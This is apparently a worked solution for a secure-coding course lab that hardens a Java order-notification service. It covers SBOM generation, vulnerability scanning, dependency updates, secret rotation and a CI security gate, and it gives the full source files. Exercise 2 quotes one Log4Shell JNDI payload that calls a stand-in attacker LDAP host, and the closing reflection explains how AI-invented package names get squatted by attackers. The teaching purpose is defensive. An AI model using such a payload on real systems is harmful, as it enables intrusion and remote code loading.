# Lab 6 -- Securing a Service and Its Supply Chain
## Worked Solution

> **Course:** Clean Code: Software Craftsmanship
> **Module:** VII. Secure by Design and the Software Supply Chain
> **Version:** December 8, 2026

---

## How to Use This Solution

Use this file to check your work after each exercise, or for a hint if you are stuck. The scanner output in this file is what you should see in December 2026. Vulnerability databases change every day, so a scan on a later date may list more findings than shown here. When that happens, the method is the same: read each finding, decide whether it matters, and update, replace or record it.

The checkpoint questions are about trade-offs. The answers below are points to consider in the discussion, not the only correct answers.

---

## Project Structure

```text
order-notifications/
  pom.xml                                       log4j 2.26.1, snakeyaml 2.7, no commons-text
  .gitignore
  .gitleaksignore                               the reviewed history finding
  ASSESSMENT.md
  security-check.ps1                            the gate: full check, or -PreCommit
  .githooks/pre-commit                          calls security-check.ps1 -PreCommit
  .github/workflows/security.yml                the full check on every push
  src/main/java/com/example/notifications/
    NotificationTemplates.java                  unchanged
    OrderNotifier.java                          own placeholder method instead of StringSubstitutor
    NotificationSettings.java                   key from NOTIFICATION_API_KEY, fails fast
  src/main/resources/
    templates.yml                               unchanged
    notification.properties                     URL only, no key
    log4j2.xml                                  unchanged
  src/test/java/com/example/notifications/
    OrderNotifierTest.java                      5 tests
    NotificationSettingsTest.java               3 tests
```

The commit history at the end of the lab:

```text
ci: add the security gate and the pre-commit hook
chore: record the rotated notification key as reviewed
fix: read the notification API key from the environment
fix(deps): update log4j and snakeyaml, replace commons-text
Order notification service
```

---

## Exercise 1 -- The SBOM

### Expected results

| Question | Answer |
|---|---|
| Components in the SBOM | 6: five libraries and the service's own JAR |
| Not declared in `pom.xml` | `commons-lang3` 3.11, brought in by `commons-text` 1.9 |

`log4j-api` is declared in this POM, but in many projects it is not: `log4j-core` depends on it, so it would arrive transitively anyway.

### Checkpoint discussion points

1. **Who reviewed the code?** Usually nobody on the team. Choosing a well-known library is a reasonable trust decision, but it is a decision about the project and its maintainers, not a review of the code. Transitive dependencies were not even chosen: nobody decided to ship `commons-lang3`.
2. **SBOM from the artifact.** The POM says what you asked for; the artifact shows what you got, after dependency resolution, version conflicts, shading and anything added by plugins. A hand-written list is out of date the day after it is written. For deployment and incident response, you want the list that matches the bits you shipped. Generating it from the build output at build time, and keeping it with the build, gives you that.

---

## Exercise 2 -- Known Vulnerabilities

### Expected results

Grype reports several critical and high findings. The important ones:

| Component | Vulnerability | Severity | Fixed in | Reachable here? |
|---|---|---|---|---|
| `log4j-core` 2.14.1 | CVE-2021-44228 (Log4Shell) and several later Log4j CVEs | Critical | 2.15.0 for this CVE; 2.17.1 or later for all of the 2021 ones | **Yes.** The order ID comes from outside and is logged. An order ID of `${jndi:ldap://attacker/x}` makes 2.14.1 contact the attacker's server. |
| `commons-text` 1.9 | CVE-2022-42889 (Text4Shell) | Critical | 1.10.0 | **No, today.** The service uses `new StringSubstitutor(map)`, which only looks up keys in the map. The dangerous lookups are enabled by `StringSubstitutor.createInterpolator()`, which the service does not call. |
| `snakeyaml` 1.33 | CVE-2022-1471 | High | 2.0 | **No, today.** The only YAML document parsed is `templates.yml`, which is packaged in the service's own JAR. An attacker would have to control that file. |
| `commons-lang3` 3.11 | CVE-2025-48924 | Medium | 3.18.0 | **Almost certainly not.** The service does not call `ClassUtils.getClass`, and nothing passes user input to it. |

The exit code with `--fail-on high` is `1`.

### Checkpoint discussion points

1. **Fix the unreachable ones too?** Points to consider:
   - Reachability is a judgment about today's code. It changes with one refactoring: someone switches to `createInterpolator()` to get `${date:...}` support, or loads templates from a database that an administrator screen can edit, and the vulnerability becomes reachable without anyone touching the POM.
   - Your judgment is also not free. Every time the scanner reports the same finding, someone has to re-check it. Updating once is usually cheaper than re-justifying forever.
   - Reachability is still valuable for **priority**: it tells you to fix Log4j today and the others this week, and it tells you what to look for in logs during an incident.
   - Some tools analyze reachability automatically, by checking whether the vulnerable function is called. They reduce noise but have both false positives and false negatives; treat their output as a hint, as you did here.
2. **Logging and trust boundaries.** Log4Shell happened because a logging library treated logged data as instructions. Anything that crosses a trust boundary is data, and every library that touches it must keep it that way: a logger, a template engine and a YAML parser are all interpreters if you let them be. The module's point about understanding what frameworks do with data applies directly: few of the teams affected by Log4Shell knew that Log4j evaluated lookups in parameters.
3. **Severity in context.** The CVSS severity is a worst case across all users of a library. A Medium can matter more when it is reachable from the internet in your service and the Critical is not reachable at all, or when the Medium affects a service holding sensitive data. Some teams combine severity with exploit likelihood (EPSS) and known-exploited lists (such as CISA KEV) to prioritize. Grype shows EPSS and a risk score for this reason.

---

## Exercise 3 -- Fixing the Dependencies

### Expected results

| Component | Action | Result |
|---|---|---|
| `log4j-api`, `log4j-core` | Update | 2.26.1 |
| `snakeyaml` | Update | 2.7 |
| `commons-text` | Replace | `OrderNotifier.fill`, about five lines; `commons-lang3` is removed with it |

After the fix, Syft reports 4 packages, Grype reports `No vulnerabilities found`, and the exit code is `0`. The tests report `Tests run: 6`.

If Grype reports a new finding for Log4j 2.26.1 or SnakeYAML 2.7, check whether a newer release fixes it. If not, record it and decide, as in Exercise 2, whether it is reachable.

### Checkpoint discussion points

1. **What else did the replacement save?** Two fewer JAR files to download, scan, update and audit; a smaller artifact; one fewer project whose security record you depend on; and a dependency tree that no longer changes when `commons-text` changes its own dependencies. It also removed a feature, interpolation lookups, that the service never wanted.
2. **When is replacing the wrong choice?** Points to consider:
   - Replace when you use a small, simple part of a library and the replacement is short, obvious and testable. A five-line, one-pass substitution with tests is a good example.
   - Do not replace parsers, cryptography, authentication, date and time handling or anything with a long history of subtle bugs. Your version will have the same bugs without the years of fixes.
   - Size of your code is not the only measure: a mature library with an active security process may be safer than your own code even if you only use a little of it.
   - The decision belongs in the commit message or a short design note, so the next developer does not add `commons-text` back for a convenience method.
3. **Next month.** Probably not. New vulnerabilities are published every day for existing versions. A clean scan is a statement about today's database. That is why the scan runs on every push, and why teams also run it on a schedule against the main branch and against what is deployed, even when nobody commits.

---

## Exercise 4 -- The Secret in the History

### Expected results

| Step | Result |
|---|---|
| First scan | 1 finding: `generic-api-key` in `src/main/resources/notification.properties`, line 2, in the first commit. Exit code `1`. |
| After moving the key | The same finding, from the same first commit. Exit code `1`. |
| After `.gitleaksignore` | No leaks found. Exit code `0`. |

Why removing the key is not enough: the first commit still contains it, and every clone of the repository contains that commit. `git show <first commit>:src/main/resources/notification.properties` prints the key.

Steps to rotate a real key:

1. Issue a new key at the provider and put it in the environment or secrets manager of every place the service runs.
2. Deploy, and confirm the service works with the new key.
3. Revoke the old key at the provider.
4. Check the provider's logs for use of the old key since it was committed.
5. Record the rotation: what was exposed, when, and the date of the next planned rotation.

If the service can accept two keys during the change, steps 1 to 3 cause no downtime. That is a design decision worth making before you need it.

### Checkpoint discussion points

1. **Rewriting history.** `git filter-repo` removes the key from your copy of the repository, and a force push removes it from the server. It does not remove it from clones, forks, CI caches, pull request views or anyone's local copy, and it changes the hash of every later commit, which disrupts everyone working on the repository. Rotation is still required. Teams rewrite history anyway when the secret cannot be rotated quickly, when the repository is about to be made public, or when policy or regulation requires it. In that case, contact the hosting provider too: GitHub, for example, can remove cached views of commits.
2. **A public ignore file.** The fingerprint does not contain the secret, so the file itself is not a leak. The risk is that the file becomes a way to silence the scanner. In review, check that each new entry names one specific finding, that the comment says why it is acceptable, and that the secret was actually rotated. An entry without a rotation record should be rejected. Some teams require a security reviewer to approve changes to this file, for example with a CODEOWNERS rule.
3. **Inventory and expiry.** A secrets manager (such as HashiCorp Vault, AWS Secrets Manager or Azure Key Vault) gives you all three: a list of secrets and who can read them, expiry dates, and rotation, often automatic. Without one, you need at least a maintained list of each secret, its owner, where it is used and when it expires. Better still, remove the long-lived secret: many providers and clouds support short-lived credentials issued to the workload, such as OpenID Connect tokens in CI.

---

## Exercise 5 -- The Gate

### Expected results

| Task | Result |
|---|---|
| 5.1 Full check | Four `==` sections, then `All security checks passed.` |
| 5.2 SnakeYAML 1.33 | CVE-2022-1471 listed, then `FAILED: Known vulnerabilities (high or critical fail the check)` |
| 5.4 Commit a secret | The hook reports a `generic-api-key` finding in `backup.properties` and `FAILED: Secrets in staged changes`; no commit is created |
| 5.5 Commit the gate | The hook passes, the commit completes |

### Checkpoint discussion points

1. **Why only secrets before a commit?** The full check takes about a minute, mostly for the build and the database check. A pre-commit hook that takes a minute gets skipped with `--no-verify`, and then it protects nothing. Secrets are the one problem that must be caught before the commit exists, because afterwards the only fix is rotation. A vulnerable dependency in a local commit costs nothing until it is pushed and built, and CI catches it there.
2. **A failure without a change.** This is the gate working: something in the world changed, and the build now ships a known vulnerability. But a red build that blocks unrelated work causes pressure to disable the check. Points to consider:
   - Keep the vulnerability scan blocking on pull requests, where the author can fix it, and run a scheduled scan on the main branch that opens an issue instead of blocking.
   - Have a documented way to accept a finding temporarily, with an owner and an expiry date, similar to `.gitleaksignore`. Grype supports this with an ignore list in its configuration file.
   - Use tools that open update pull requests automatically, such as Dependabot or Renovate, so the fix is usually waiting before anyone notices the failure.
3. **Before relying on it.** Ideas to discuss:
   - Pin the GitHub Actions and the Docker images by digest or commit hash, not just by tag, and update them with an automated tool.
   - Run the scans against the image or artifact you deploy, not only the build folder.
   - Add the hook setup to the project's README or a setup script, since `core.hooksPath` is per clone.
   - Add license checks to the dependency scan, and a static analysis tool such as Semgrep or SonarQube for the code itself.
   - Use the push protection and secret scanning features of the hosting platform as a second layer behind the hook.
   - Decide who owns the findings: a gate that fails with nobody responsible for fixing it becomes a gate that is turned off.

---

## Final Reflection Points

1. **What would a code review have found?** Probably the key in `notification.properties`, if the reviewer looked at configuration files. Probably not the vulnerable versions: they are one line each in the POM, and they look exactly like safe versions. Almost certainly not `commons-lang3`, which does not appear in any file in the repository. This is the module's central point: the code you write is a minority of the code you ship, and reviewing it well is necessary but not enough.
2. **AI agents and new packages.** A package that does not exist fails the build, which is the best case. The real risk is a package that an attacker registered under a name that AI assistants tend to invent ("slopsquatting"), or a new package with an install script. Today's gate would scan it, but a brand new malicious package has no published vulnerabilities yet, so Grype would report nothing. What helps:
   - Review every dependency an agent adds as a design decision, in its own commit.
   - Check new packages for age, maintainers and download history before accepting them.
   - Use a private registry or proxy that only serves approved packages.
   - Run agents without the ability to publish or to read real secrets.

---

## Source Files

These are the files at the end of the lab. The `.gitleaksignore` fingerprint is specific to your repository; yours has your own commit hash.

### `pom.xml`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<project xmlns="http://maven.apache.org/POM/4.0.0"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 https://maven.apache.org/xsd/maven-4.0.0.xsd">
    <modelVersion>4.0.0</modelVersion>

    <groupId>com.example</groupId>
    <artifactId>order-notifications</artifactId>
    <version>1.0.0</version>

    <properties>
        <maven.compiler.release>25</maven.compiler.release>
        <project.build.sourceEncoding>UTF-8</project.build.sourceEncoding>
        <log4j.version>2.26.1</log4j.version>
        <snakeyaml.version>2.7</snakeyaml.version>
    </properties>

    <dependencyManagement>
        <dependencies>
            <dependency>
                <groupId>org.junit</groupId>
                <artifactId>junit-bom</artifactId>
                <version>6.0.0</version>
                <type>pom</type>
                <scope>import</scope>
            </dependency>
        </dependencies>
    </dependencyManagement>

    <dependencies>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-api</artifactId>
            <version>${log4j.version}</version>
        </dependency>
        <dependency>
            <groupId>org.apache.logging.log4j</groupId>
            <artifactId>log4j-core</artifactId>
            <version>${log4j.version}</version>
        </dependency>
        <dependency>
            <groupId>org.yaml</groupId>
            <artifactId>snakeyaml</artifactId>
            <version>${snakeyaml.version}</version>
        </dependency>
        <dependency>
            <groupId>org.junit.jupiter</groupId>
            <artifactId>junit-jupiter</artifactId>
            <scope>test</scope>
        </dependency>
    </dependencies>

    <build>
        <plugins>
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-compiler-plugin</artifactId>
                <version>3.14.0</version>
            </plugin>
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-surefire-plugin</artifactId>
                <version>3.5.3</version>
            </plugin>
            <plugin>
                <!-- Copies every runtime dependency into target/dependency, so the SBOM lists what the service ships. -->
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-dependency-plugin</artifactId>
                <version>3.8.1</version>
                <executions>
                    <execution>
                        <id>copy-runtime-dependencies</id>
                        <phase>package</phase>
                        <goals>
                            <goal>copy-dependencies</goal>
                        </goals>
                        <configuration>
                            <includeScope>runtime</includeScope>
                        </configuration>
                    </execution>
                </executions>
            </plugin>
        </plugins>
    </build>
</project>
```

### `.gitignore`

```text
target/
.idea/
*.iml
sbom.cdx.json
```

### `.gitleaksignore`

```text
# Findings reviewed and accepted. One fingerprint per line, copied from the Gitleaks report.
# The key below was committed by mistake in the first commit. It was revoked and replaced
# on <date> (ticket or note: <reference>). The replacement is read from NOTIFICATION_API_KEY.
<commit>:src/main/resources/notification.properties:generic-api-key:2
```

### `security-check.ps1`

```powershell
# Security gate for the order notification service.
#   .\security-check.ps1             full check: build, SBOM, dependency scan, secrets in all history
#   .\security-check.ps1 -PreCommit  fast check: secrets in the staged changes only (used by the Git hook)
# The tool versions are pinned. Change them on purpose, in a commit of their own, never by pulling "latest".
param([switch]$PreCommit)

$Syft     = 'anchore/syft:v1.57.1'
$Grype    = 'anchore/grype:v0.117.0'
$Gitleaks = 'zricethezav/gitleaks:v8.30.1'

# The repository is mounted into the container, where Git sees a different owner. This tells Git to trust it.
$TrustRepo = @('-e', 'GIT_CONFIG_COUNT=1', '-e', 'GIT_CONFIG_KEY_0=safe.directory', '-e', 'GIT_CONFIG_VALUE_0=*')

function Invoke-Check([string]$Name, [scriptblock]$Command) {
    Write-Host "== $Name" -ForegroundColor Cyan
    & $Command
    if ($LASTEXITCODE -ne 0) {
        Write-Host "FAILED: $Name" -ForegroundColor Red
        exit 1
    }
}

if ($PreCommit) {
    Invoke-Check 'Secrets in staged changes' {
        docker run --rm -v "${PWD}:/repo" @TrustRepo $Gitleaks git /repo --pre-commit --staged --redact --verbose
    }
    exit 0
}

Invoke-Check 'Build' {
    mvn --quiet clean package
}
Invoke-Check 'SBOM' {
    docker run --rm -v "${PWD}:/src" $Syft scan dir:/src/target -o cyclonedx-json=/src/sbom.cdx.json
}
Invoke-Check 'Known vulnerabilities (high or critical fail the check)' {
    docker run --rm -v "${PWD}:/src" -v grype-db:/grype-db -e GRYPE_DB_CACHE_DIR=/grype-db $Grype sbom:/src/sbom.cdx.json --by-cve --fail-on high
}
Invoke-Check 'Secrets in the whole Git history' {
    docker run --rm -v "${PWD}:/repo" @TrustRepo $Gitleaks git /repo --redact --verbose
}
Write-Host 'All security checks passed.' -ForegroundColor Green
```

### `.githooks/pre-commit`

Created with `[IO.File]::WriteAllText` in Task 5.3, so that it has Unix line endings.

```sh
#!/bin/sh
exec powershell.exe -NoProfile -ExecutionPolicy Bypass -File ./security-check.ps1 -PreCommit
```

### `.github/workflows/security.yml`

```yaml
name: security

on:
  push:
  pull_request:

# The workflow only reads the repository. A compromised step cannot push code or change releases.
permissions:
  contents: read

jobs:
  scan:
    runs-on: ubuntu-latest
    env:
      SYFT: anchore/syft:v1.57.1
      GRYPE: anchore/grype:v0.117.0
      GITLEAKS: zricethezav/gitleaks:v8.30.1
    steps:
      - name: Check out the full history
        uses: actions/checkout@v5
        with:
          fetch-depth: 0   # Gitleaks needs every commit, not just the latest one

      - name: Set up Java
        uses: actions/setup-java@v5
        with:
          distribution: temurin
          java-version: '25'
          cache: maven

      - name: Build and test
        run: mvn --batch-mode package

      - name: Generate the SBOM
        run: docker run --rm -v "$PWD:/src" "$SYFT" scan dir:/src/target -o cyclonedx-json=/src/sbom.cdx.json

      - name: Scan dependencies for known vulnerabilities
        run: docker run --rm -v "$PWD:/src" "$GRYPE" sbom:/src/sbom.cdx.json --by-cve --fail-on high

      - name: Scan the history for secrets
        run: >
          docker run --rm -v "$PWD:/repo"
          -e GIT_CONFIG_COUNT=1 -e GIT_CONFIG_KEY_0=safe.directory -e GIT_CONFIG_VALUE_0='*'
          "$GITLEAKS" git /repo --redact --verbose

      - name: Keep the SBOM with the build
        if: always()
        uses: actions/upload-artifact@v4
        with:
          name: sbom
          path: sbom.cdx.json
```

### `src/main/java/com/example/notifications/NotificationTemplates.java`

```java
package com.example.notifications;

import java.io.IOException;
import java.io.InputStream;
import java.io.UncheckedIOException;
import java.util.Map;

import org.yaml.snakeyaml.Yaml;

/** Message templates, loaded from templates.yml on the classpath. */
public final class NotificationTemplates {

    private final Map<String, String> templates;

    private NotificationTemplates(Map<String, String> templates) {
        this.templates = Map.copyOf(templates);
    }

    public static NotificationTemplates load() {
        try (InputStream in = NotificationTemplates.class.getResourceAsStream("/templates.yml")) {
            if (in == null) {
                throw new IllegalStateException("templates.yml not found on the classpath");
            }
            Map<String, String> templates = new Yaml().load(in);
            return new NotificationTemplates(templates);
        } catch (IOException e) {
            throw new UncheckedIOException("Cannot read templates.yml", e);
        }
    }

    public String get(String name) {
        String template = templates.get(name);
        if (template == null) {
            throw new IllegalArgumentException("No template named " + name);
        }
        return template;
    }
}
```

### `src/main/java/com/example/notifications/OrderNotifier.java`

```java
package com.example.notifications;

import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;

/** Builds the messages sent to customers when something happens to their order. */
public class OrderNotifier {

    private static final Logger LOG = LogManager.getLogger(OrderNotifier.class);

    /** A placeholder such as ${orderId}. Only letters, digits and underscores are allowed in the name. */
    private static final Pattern PLACEHOLDER = Pattern.compile("\\$\\{(\\w+)}");

    private final NotificationTemplates templates;

    public OrderNotifier(NotificationTemplates templates) {
        this.templates = templates;
    }

    /** The message for an order event, such as "shipped" or "delivered". */
    public String message(String event, String orderId, String customer) {
        Map<String, String> values = Map.of("orderId", orderId, "customer", customer);
        String text = fill(templates.get(event), values);
        LOG.info("Prepared {} notification for order {}", event, orderId);
        return text;
    }

    /**
     * Replaces each placeholder with its value in a single pass. Values are inserted as plain text:
     * a value that itself looks like a placeholder is not expanded again.
     */
    static String fill(String template, Map<String, String> values) {
        return PLACEHOLDER.matcher(template)
                .replaceAll(match -> Matcher.quoteReplacement(values.getOrDefault(match.group(1), match.group())));
    }
}
```

### `src/main/java/com/example/notifications/NotificationSettings.java`

```java
package com.example.notifications;

import java.io.IOException;
import java.io.InputStream;
import java.io.UncheckedIOException;
import java.util.Map;
import java.util.Properties;

/**
 * Connection settings for the notification provider. The URL is configuration and lives in
 * notification.properties. The API key is a secret and comes from the environment.
 */
public record NotificationSettings(String apiUrl, String apiKey) {

    static final String API_KEY_VARIABLE = "NOTIFICATION_API_KEY";

    public static NotificationSettings load() {
        return load(System.getenv());
    }

    static NotificationSettings load(Map<String, String> environment) {
        String apiKey = environment.get(API_KEY_VARIABLE);
        if (apiKey == null || apiKey.isBlank()) {
            throw new IllegalStateException("Set the " + API_KEY_VARIABLE + " environment variable");
        }
        return new NotificationSettings(readProperties().getProperty("notification.api.url"), apiKey);
    }

    private static Properties readProperties() {
        Properties properties = new Properties();
        try (InputStream in = NotificationSettings.class.getResourceAsStream("/notification.properties")) {
            properties.load(in);
        } catch (IOException e) {
            throw new UncheckedIOException("Cannot read notification.properties", e);
        }
        return properties;
    }

    /** Keeps the key out of logs and stack traces if the settings object is ever printed. */
    @Override
    public String toString() {
        return "NotificationSettings[apiUrl=" + apiUrl + ", apiKey=****]";
    }
}
```

### `src/main/resources/templates.yml`

```yaml
shipped: "Hello ${customer}, your order ${orderId} has shipped."
delivered: "Hello ${customer}, your order ${orderId} has been delivered."
```

### `src/main/resources/notification.properties`

```properties
notification.api.url=https://notify.example.com/v1/messages
```

### `src/main/resources/log4j2.xml`

```xml
<?xml version="1.0" encoding="UTF-8"?>
<Configuration status="WARN">
    <Appenders>
        <Console name="Console" target="SYSTEM_OUT">
            <PatternLayout pattern="%d{HH:mm:ss} %-5level %logger{1} - %msg%n"/>
        </Console>
    </Appenders>
    <Loggers>
        <Root level="info">
            <AppenderRef ref="Console"/>
        </Root>
    </Loggers>
</Configuration>
```

### `src/test/java/com/example/notifications/OrderNotifierTest.java`

```java
package com.example.notifications;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertThrows;

import java.util.Map;

import org.junit.jupiter.api.Test;

class OrderNotifierTest {

    private final OrderNotifier notifier = new OrderNotifier(NotificationTemplates.load());

    @Test
    void fillsInTheShippedTemplate() {
        assertEquals("Hello Alice, your order A-100 has shipped.", notifier.message("shipped", "A-100", "Alice"));
    }

    @Test
    void rejectsUnknownEvents() {
        assertThrows(IllegalArgumentException.class, () -> notifier.message("lost", "A-100", "Alice"));
    }

    @Test
    void insertsValuesAsPlainText() {
        assertEquals("Hello ${orderId}, your order A-100 has shipped.",
                notifier.message("shipped", "A-100", "${orderId}"));
    }

    @Test
    void leavesUnknownPlaceholdersAlone() {
        assertEquals("Total: ${total}", OrderNotifier.fill("Total: ${total}", Map.of()));
    }

    @Test
    void handlesDollarSignsAndBackslashesInValues() {
        assertEquals("Paid $5 \\ thanks", OrderNotifier.fill("Paid ${amount} thanks", Map.of("amount", "$5 \\")));
    }
}
```

### `src/test/java/com/example/notifications/NotificationSettingsTest.java`

```java
package com.example.notifications;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.util.Map;

import org.junit.jupiter.api.Test;

class NotificationSettingsTest {

    @Test
    void readsTheKeyFromTheEnvironment() {
        NotificationSettings settings = NotificationSettings.load(Map.of("NOTIFICATION_API_KEY", "test-key"));
        assertEquals("https://notify.example.com/v1/messages", settings.apiUrl());
        assertEquals("test-key", settings.apiKey());
    }

    @Test
    void failsFastWhenTheKeyIsMissing() {
        IllegalStateException e = assertThrows(IllegalStateException.class, () -> NotificationSettings.load(Map.of()));
        assertTrue(e.getMessage().contains("NOTIFICATION_API_KEY"));
    }

    @Test
    void neverPrintsTheKey() {
        NotificationSettings settings = NotificationSettings.load(Map.of("NOTIFICATION_API_KEY", "test-key"));
        assertFalse(settings.toString().contains("test-key"));
    }
}
```

---

*End of Lab 6 Solution*
